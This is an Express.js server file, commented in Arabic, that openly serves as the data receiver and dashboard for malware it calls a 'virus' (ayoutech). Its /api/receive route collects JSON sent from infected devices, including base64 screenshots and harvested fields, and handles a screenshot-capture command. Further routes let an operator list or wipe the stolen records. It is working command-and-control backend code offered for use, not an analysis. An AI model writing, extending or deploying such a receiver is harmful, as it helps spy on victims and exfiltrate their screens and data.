// ================================================================
// 🛡️ DIG - Final Receiver Server Core (Node.js / Express)
// ================================================================
const express = require('express');
const bodyParser = require('body-parser');
const cors = require('cors');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// قاعدة بيانات وهمية في الذاكرة (للاختبارات والمحاكاة)
let records = [];

// ================================================================
// MIDDLEWARE CONFIGURATION
// ================================================================

// 1. CORS Configuration: يسمح بالاتصال من أي مكان، وهو حيوي في بيئة التطوير
app.use(cors({
    origin: '*', // يسمح بالوصول من أي مصدر (المتصفح / تطبيق الأندرويد)
    methods: ['GET', 'POST', 'DELETE']
}));

// 2. Body Parser: ضروري لاستقبال حمولات JSON كبيرة (مثل البيانات المجمعة والصور)
app.use(bodyParser.json({ limit: '10mb' })); 

// 3. Static File Serving: لخدمة ملف HTML (index.html)
app.use(express.static(path.join(__dirname, 'public')));

// ================================================================
// ROUTES IMPLEMENTATION
// ================================================================

// ----------------------------------------------------
// 1. GET /: الواجهة الأمامية (لوحة التحكم)
// ----------------------------------------------------
app.get('/', (req, res) => {
  // يتم إرسال ملف HTML الذي قمت بتعديله
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// ----------------------------------------------------
// 2. POST /api/receive: مسار استقبال البيانات من الفيروس (ayoutech)
// ----------------------------------------------------
app.post('/api/receive', (req, res) => {
    const data = req.body;
    console.log('📥 [VIRUS INCOMING] Data received:', JSON.stringify(data, null, 2));

    let record = {};
    const timestamp = new Date().toISOString();
    let fields = {};
    let imageUrl = null;
    let eventType = 'Data_Stream'; // النوع الافتراضي للبيانات السارية

    // 🚨 التحقق من الأمر التشغيلي المخصص من الفيروس
    if (data.action === 'capture_screenshot') {
        // هذا هو السيناريو الذي طلبنا فيه تشغيل أمر خارجي
        console.warn("🚨 [VIRUS ALERT] Triggered: Screenshot Capture Protocol Executed.");

        fields = {
            Event_Type: 'Screenshot_Capture',
            Request_Time: timestamp,
            Source_Engine: 'AYOUTECH'
        };
        // إذا أرسل الفيروس بيانات إضافية مع الأمر (للتوثيق)، نضعها هنا
        if (data.extra_context) {
             fields.Extra_Context = data.extra_context;
        }

    } else {
        // 🌟 المعالجة القياسية (المعتمدة على صيغة الفيروس: JSON مُجمَّع)

        // 1. استخراج البيانات المُجمعة (التي تحتوي على الصورة كـ Base64)
        if (data.screenshot_data) {
            // نفترض أن الفيروس يرسل الصورة كنص Base64 مباشر لتكون هي 'imageUrl'
            imageUrl = data.screenshot_data;

            // نأخذ الحقول النصية المرافقة
            fields = data.fields || {};
            eventType = 'Data_Snapshot';

        } else {
            // إذا لم تكن هناك صورة، نعتبر أنها بيانات نصية فقط
            fields = data.fields || {};
            eventType = 'Text_Log';
        }
    }

    record = {
        fields: fields,
        timestamp: timestamp,
        imageUrl: imageUrl, // هذا هو الرابط/النص المشفر للصورة
        eventType: eventType // لتصنيف السجل في الواجهة
    };

    // إضافة السجل إلى قاعدة البيانات المؤقتة
    records.push(record);
    console.log(`✅ [SUCCESS] Record added successfully. Total records: ${records.length}`);

    // رد إيجابي لتأكيد وصول البيانات للفيروس
    res.status(200).json({ success: true, message: 'Data successfully ingested by DIG Receiver.' });
});

// ----------------------------------------------------
// 3. GET /api/data: مسار جلب البيانات (للوحة HTML)
// ----------------------------------------------------
app.get('/api/data', (req, res) => {
    // إرسال جميع السجلات المخزنة
    res.status(200).json(records);
});

// ----------------------------------------------------
// 4. DELETE /api/data: مسار مسح البيانات
// ----------------------------------------------------
app.delete('/api/data', (req, res) => {
    records = [];
    res.status(200).json({ success: true, message: 'All records cleared from memory.' });
});

app.get('/', (req, res) => {
  const fs = require('fs');
  const p1 = path.join(__dirname, 'public', 'index.html');
  const p2 = path.join(__dirname, 'index.html');
  res.sendFile(fs.existsSync(p1) ? p1 : p2);
});

app.get('/api/receive', (req, res) => {
  res.status(200).json(records);
});

app.delete('/api/receive', (req, res) => {
  records = [];
  res.status(200).json({ success: true, message: 'All records cleared from memory.' });
});

// ================================================================
// START SERVER
// ================================================================
app.listen(PORT, '0.0.0.0', () => {
  console.log('=======================================================');
  console.log(`🚀 DIG Receiver Server LIVE`);
  console.log(`🌐 Accessible at: http://localhost:${PORT}`);
  console.log(`📥 Listening for Virus POSTs at: http://localhost:${PORT}/api/receive`);
  console.log('=======================================================');
});

// ** تذكير: تأكد أن ملف index.html موجود في مجلد 'public' **
